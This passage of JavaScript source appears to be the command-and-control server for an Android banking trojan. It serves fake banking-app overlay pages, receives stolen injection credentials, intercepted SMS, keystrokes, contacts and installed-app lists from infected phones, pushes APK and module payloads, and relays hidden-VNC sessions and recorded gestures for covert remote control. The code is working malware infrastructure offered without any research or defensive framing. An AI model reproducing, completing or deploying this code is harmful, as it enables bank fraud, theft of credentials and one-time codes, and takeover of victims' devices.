      let autoInj = 'null';
      for (const app of appList) {
        const inj = state.injections.get(app);
        if (!inj) {
          continue;
        }
        allInjections += `:${inj.app}`;
        if (stableString(inj.status) === '1') {
          autoInj += `:${inj.app}`;
        }
      }

      bot.banks = allInjections;
      const settings = ensureBotSettings(idbot);
      settings.activeInjection = autoInj;
      bot.updateSettings = '1';

      responsePayload = allInjections || '||no||';
      break;
    }

    case 'getinj': {
      const injectName = stableString(payload.inject);
      const inj = state.injections.get(injectName);
      if (!inj) {
        responsePayload = '';
      } else {
        const maybeDecoded = base64Decode(inj.html);
        responsePayload = maybeDecoded || stableString(inj.html);
      }
      break;
    }

    case 'geticon': {
      const injectName = stableString(payload.inject);
      const inj = state.injections.get(injectName);
      responsePayload = inj ? stableString(inj.icon) : '';
      break;
    }

    case 'sendInjectLogs': {
      const idbot = stableString(payload.idbot);
      const idinj = stableString(payload.idinject);
      const application = stableString(payload.application);
      const logs = base64Encode(stableString(payload.logs));
      const tag = stableString(payload.tag || 'test');

      const existingIndex = state.logsBank.findIndex((x) => x.idinj === idinj);
      if (existingIndex >= 0) {
        state.logsBank[existingIndex] = {
          ...state.logsBank[existingIndex],
          logs,
          tag,
        };
      } else {
        state.logsBank.push({
          idinj,
          idbot,
          application,
          logs,
          comment: '',
          tag,
        });
      }

      const settings = ensureBotSettings(idbot);
      settings.activeInjection = stableString(settings.activeInjection).replace(`:${application}`, '');
      responsePayload = 'ok';
      break;
    }

    case 'sendSmsLogs': {
      const idbot = stableString(payload.idbot);
      const logsRaw = stableString(payload.logs);
      const dateToDevice = stableString(payload.date);
      const arr = ensureArrayMap(state.logsSMS, idbot);
      const parts = logsRaw.split('::endLog::');
      const blocked = new Set([
        'KE1PRDE3KSAgfCBlcnJvciBvZmYgcHJvdGVjdCBqYXZhLmxhbmcuTnVtYmVyRm9ybWF0RXhjZXB0aW9uOiBGb3IgaW5wdXQgc3RyaW5nOiAiIg==',
        'QkxPQ0sgRElTQUJMRSBBRE1JTg==',
      ]);
      for (const line of parts) {
        if (line.length <= 4) {
          continue;
        }
        const encoded = base64Encode(line.replace(/::endLog::/g, ''));
        if (blocked.has(encoded)) {
          continue;
        }
        arr.push({
          logs: encoded,
          datetoserver: nowMySqlDate(),
          datetodevice: dateToDevice,
        });
      }
      responsePayload = 'ok';
      break;
    }

    case 'sendKeylogger': {
      const idbot = stableString(payload.idbot);
      const logsRaw = stableString(payload.logs);
      const arr = ensureArrayMap(state.keylogger, idbot);
      const parts = logsRaw.split(':endlog:');
      for (const line of parts) {
        if (line.length <= 4) {
          continue;
        }
        arr.push(base64Encode(line.replace(/:endlog:/g, '')));
      }
      responsePayload = 'ok';
      break;
    }

    case 'timeInject': {
      const idbot = stableString(payload.idbot);
      const inject = stableString(payload.inject);
      if (inject === 'banks') {
        const bot = getBot(idbot);
        if (bot) {
          const settings = ensureBotSettings(idbot);
          if (!settings.activeInjection) {
            settings.activeInjection = stableString(bot.banks);
          }
          bot.updateSettings = '1';
        }
        responsePayload = 'ok_banks';
      } else {
        responsePayload = '';
      }
      break;
    }

    case 'getModule': {
      const modulePath = getModulePath();
      if (fs.existsSync(modulePath)) {
        responsePayload = fs.readFileSync(modulePath).toString('base64');
      } else {
        responsePayload = '';
      }
      break;
    }

    case 'getinstallapk': {
      const app = stableString(payload.app);
      if (state.uploadedApps.has(app)) {
        responsePayload = state.uploadedApps.get(app);
        break;
      }
      const appPath = getInstalledAppPath(app);
      if (fs.existsSync(appPath)) {
        responsePayload = fs.readFileSync(appPath).toString('base64');
      } else {
        responsePayload = '';
      }
      break;
    }

    case 'sendListSavedSMS': {
      const idbot = stableString(payload.idbot);
      state.logsBotsSMS.set(idbot, base64Encode(stableString(payload.logs)));
      responsePayload = 'ok';
      break;
    }

    case 'sendListPhoneNumbers': {
      const idbot = stableString(payload.idbot);
      state.logsPhoneNumber.set(idbot, base64Encode(stableString(payload.logs)));
      responsePayload = 'ok';
      break;
    }

    case 'sendListApplications': {
      const idbot = stableString(payload.idbot);
      state.logsListApplications.set(idbot, base64Encode(stableString(payload.logs)));
      responsePayload = 'ok';
      break;
    }

    default:
      responsePayload = '';
  }

  res.type('text/plain').send(gateEncrypt(responsePayload, usedGateKey));
}

apiApp.get('/', (_req, res) => {
  res.json({ ok: true, service: 'phoenix-memory-backend', apiPort: API_PORT, vncPort: VNC_PORT });
});

apiApp.post(['/restapi.php', '/restapi', '/backend/files/tor/restapi.php'], handleRestapi);
apiApp.all(['/gate.php', '/gate', '/backend/files/html/gate.php'], handleGate);

const vncApp = express();
vncApp.use(cors());
vncApp.use(express.text({ type: '*/*', limit: '50mb' }));

vncApp.get('/health', (_req, res) => {
  res.type('text/plain').send('OK');
});

vncApp.all('/restart', (_req, res) => {
  for (const conn of state.vncConnections.values()) {
    conn.status = 'hvnc_off';
    conn.data = 'hvnc_off';
  }
  res.json({ message: 'ok' });
});

vncApp.post('/image', (req, res) => {
  const payload = parseVncBody(req.body);
  const id = stableString(payload.bot || payload.id || payload.ID);
  if (!id) {
    res.status(400).send('ID not provided');
    return;
  }

  const conn = state.vncConnections.get(id);
  if (!conn) {
    res.status(404).send('ID not found');
    return;
  }

  conn.image = stableString(payload.image || '');
  res.type('text/plain').send(`Image updated for connection ${id}`);
});

vncApp.post('/gesture', (req, res) => {
  const payload = parseVncBody(req.body);
  const idbot = stableString(payload.id || payload.bot);
  if (!idbot) {
    res.status(400).json({ error: 'id is required' });
    return;
  }

  const list = ensureArrayMap(state.gestures, idbot);
  list.push({
    uuid: `${Date.now()}_${state.sequence.gesture}_${randomString(8)}`,
    gesture: stableString(payload.gesture || ''),
    date: stableString(payload.date || nowMySqlDate()),
    text: stableString(payload.text || '[]'),
    type: stableString(payload.type || 'rec'),
  });
  state.sequence.gesture += 1;
  res.json({ message: 'ok' });
});

vncApp.get('/gestures/:idbot', (req, res) => {
  const idbot = stableString(req.params.idbot);
  const list = state.gestures.get(idbot) || [];
  res.json({ results: list });
});

vncApp.post('/gestures/delete', (req, res) => {
  const payload = parseVncBody(req.body);
  const idbot = stableString(payload.idbot);
  const idgesture = stableString(payload.idgesture);
  const list = state.gestures.get(idbot) || [];
  state.gestures.set(
    idbot,
    list.filter((item) => stableString(item.uuid) !== idgesture),
  );
  res.json({ message: 'ok' });
});

vncApp.get('/get/:id', (req, res) => {
  const id = stableString(req.params.id);
  const conn = state.vncConnections.get(id);
  if (!conn) {
    res.status(404).type('text/plain').send('No such connection');
    return;
  }

  if (conn.status === 'hvnc_off') {
    res.type('text/plain').send('hvnc_off');
    return;
  }

  const parsed = safeJsonParse(stableString(conn.data), null);
  if (!parsed || typeof parsed !== 'object') {
    res.status(500).send('Error parsing connection data');
    return;
  }

  renameVariables(parsed, renameMap);

  if (parsed.v === true && conn.image) {
    parsed.img = conn.image;
  }
  parsed.ls = nowDisplayDateTime();

  res.type('text/plain').send(JSON.stringify(parsed));
});

vncApp.post('/api', (req, res) => {
  const payload = parseVncBody(req.body);
  const id = stableString(payload.id);
  if (!id) {
    res.status(400).send('ID not provided');
    return;
  }

  const conn = state.vncConnections.get(id);
  if (!conn) {
    res.status(404).send('No such connection');
    return;
  }

  try {
    const raw = typeof req.body === 'string' ? req.body : JSON.stringify(payload);
    conn.ws.send(raw);
    res.type('text/plain').send(`Message sent to connection ${id}`);
  } catch {
    res.status(500).send('Failed to send message');
  }
});

const vncServer = http.createServer(vncApp);
const wsServer = new WebSocketServer({ server: vncServer, path: '/ws' });

wsServer.on('connection', (socket) => {
  let id = '';
  const remoteAddress = normalizeIp(socket?._socket?.remoteAddress || '');
  console.log(`[ws] client connected ip=${remoteAddress || 'unknown'}`);

  socket.on('message', (message) => {
    const text = Buffer.isBuffer(message) ? message.toString('utf8') : stableString(message);

    if (!id) {
      const firstPayload = safeJsonParse(text, null);
      const candidateId = stableString(firstPayload && firstPayload.id ? firstPayload.id : '');
      if (!candidateId) {
        return;
      }
      id = candidateId;
      upsertBotFromWs(id, remoteAddress);
      state.vncConnections.set(id, {
        ws: socket,
        id,
        ip: remoteAddress,
        data: '',
        image: '',
        lastConnect: new Date(),
        status: 'hvnc_off',
      });
      console.log(`[ws] id bound id=${id} ip=${remoteAddress || 'unknown'}`);
      return;
    }

    const conn = state.vncConnections.get(id);
    if (!conn) {
      return;
    }

    conn.data = text;
    conn.ip = remoteAddress || conn.ip;
    conn.lastConnect = new Date();
    upsertBotFromWs(id, remoteAddress);
    if (!text || text === 'hvnc_off') {
      conn.status = 'hvnc_off';
    } else {
      conn.status = 'on';
    }
  });

  socket.on('close', (code, reasonBuffer) => {
    const reason = Buffer.isBuffer(reasonBuffer) ? reasonBuffer.toString('utf8') : stableString(reasonBuffer);
    console.log(
      `[ws] client closed id=${id || 'unknown'} ip=${remoteAddress || 'unknown'} code=${Number(code || 0)} reason=${reason || '-'}`,
    );
    if (id) {
      state.vncConnections.delete(id);
    }
  });

  socket.on('error', (err) => {
    console.log(
      `[ws] client error id=${id || 'unknown'} ip=${remoteAddress || 'unknown'} msg=${stableString(
        err && err.message ? err.message : err,
      )}`,
    );
    if (id) {
      state.vncConnections.delete(id);
    }
  });
});

apiApp.listen(API_PORT, '0.0.0.0', () => {
  console.log(`[memory-backend] REST/Gate listening on http://0.0.0.0:${API_PORT}`);
});

vncServer.listen(VNC_PORT, '0.0.0.0', () => {
  console.log(`[memory-backend] VNC/WS listening on http://0.0.0.0:${VNC_PORT}`);
});
